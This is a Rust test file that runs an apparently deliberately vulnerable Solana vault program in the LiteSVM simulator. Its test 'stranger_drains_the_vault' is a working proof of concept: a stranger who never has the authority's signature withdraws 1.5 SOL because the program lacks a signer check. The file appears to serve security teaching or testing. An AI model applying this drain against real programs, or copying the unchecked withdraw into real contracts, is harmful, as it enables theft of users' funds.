use {
    anchor_lang::{
        prelude::Pubkey,
        solana_program::{instruction::Instruction, system_program},
        AccountDeserialize, InstructionData, ToAccountMetas,
    },
    litesvm::LiteSVM,
    solana_keypair::Keypair,
    solana_message::{Message, VersionedMessage},
    solana_signer::Signer,
    solana_transaction::versioned::VersionedTransaction,
};

const DRAIN_LAMPORTS: u64 = 1_500_000_000;
/// One signature on a legacy transaction.
const TX_FEE_LAMPORTS: u64 = 5_000;

fn send(
    svm: &mut LiteSVM,
    payer: &Keypair,
    instruction: Instruction,
    signers: &[&Keypair],
) -> Result<litesvm::types::TransactionMetadata, litesvm::types::FailedTransactionMetadata> {
    let blockhash = svm.latest_blockhash();
    let msg = Message::new_with_blockhash(&[instruction], Some(&payer.pubkey()), &blockhash);
    let tx = VersionedTransaction::try_new(VersionedMessage::Legacy(msg), signers).unwrap();
    svm.send_transaction(tx)
}

fn lamports(svm: &LiteSVM, pubkey: &Pubkey) -> u64 {
    svm.get_account(pubkey).unwrap().lamports
}

/// Deploy the compiled program into LiteSVM, fund an authority, and
/// initialize the vault with 2 SOL plus its rent-exempt minimum.
/// Returns the SVM, the authority, and the vault PDA.
fn setup() -> (LiteSVM, Keypair, Pubkey) {
    let program_id = vault_vulnerable::id();
    let authority = Keypair::new();
    let vault = Pubkey::find_program_address(&[vault_vulnerable::VAULT_SEED], &program_id).0;

    let mut svm = LiteSVM::new();
    let bytes = include_bytes!(concat!(
        env!("CARGO_TARGET_TMPDIR"),
        "/../deploy/vault_vulnerable.so"
    ));
    svm.add_program(program_id, bytes).unwrap();
    svm.airdrop(&authority.pubkey(), 5_000_000_000).unwrap();

    let instruction = Instruction::new_with_bytes(
        program_id,
        &vault_vulnerable::instruction::Initialize {}.data(),
        vault_vulnerable::accounts::Initialize {
            authority: authority.pubkey(),
            vault,
            system_program: system_program::ID,
        }
        .to_account_metas(None),
    );
    let res = send(&mut svm, &authority, instruction, &[&authority]);
    assert!(res.is_ok(), "initialize failed: {:?}", res.err());

    let vault_account = svm.get_account(&vault).unwrap();
    let mut data: &[u8] = &vault_account.data;
    let state = vault_vulnerable::Vault::try_deserialize(&mut data).unwrap();
    assert_eq!(state.authority, authority.pubkey());
    assert!(
        vault_account.lamports > vault_vulnerable::VAULT_FUNDING_LAMPORTS,
        "vault should hold the funding plus rent, got {}",
        vault_account.lamports
    );
    println!(
        "vault initialized: authority={} vault_lamports={}",
        authority.pubkey(),
        vault_account.lamports
    );

    (svm, authority, vault)
}

#[test]
fn stranger_drains_the_vault() {
    let (mut svm, _authority, vault) = setup();
    let program_id = vault_vulnerable::id();

    // The stranger has no relationship with the vault. They get
    // 1 SOL so they can pay the transaction fee, nothing more.
    let stranger = Keypair::new();
    svm.airdrop(&stranger.pubkey(), 1_000_000_000).unwrap();
    let vault_before = lamports(&svm, &vault);
    let stranger_before = lamports(&svm, &stranger.pubkey());

    // The caller account is the stranger and it is not a signer in
    // the instruction metas. The only signature on the transaction
    // is the stranger paying the fee. The authority never signs.
    let instruction = Instruction::new_with_bytes(
        program_id,
        &vault_vulnerable::instruction::Withdraw {
            amount: DRAIN_LAMPORTS,
        }
        .data(),
        vault_vulnerable::accounts::Withdraw {
            vault,
            caller: stranger.pubkey(),
            recipient: stranger.pubkey(),
        }
        .to_account_metas(None),
    );
    let res = send(&mut svm, &stranger, instruction, &[&stranger]);
    assert!(
        res.is_ok(),
        "stranger withdraw should succeed on the vulnerable program: {:?}",
        res.err()
    );

    let vault_after = lamports(&svm, &vault);
    let stranger_after = lamports(&svm, &stranger.pubkey());
    println!(
        "stranger drained {} lamports: vault {} -> {}, stranger {} -> {}",
        DRAIN_LAMPORTS, vault_before, vault_after, stranger_before, stranger_after
    );
    assert_eq!(vault_after, vault_before - DRAIN_LAMPORTS);
    assert_eq!(
        stranger_after,
        stranger_before + DRAIN_LAMPORTS - TX_FEE_LAMPORTS
    );
}
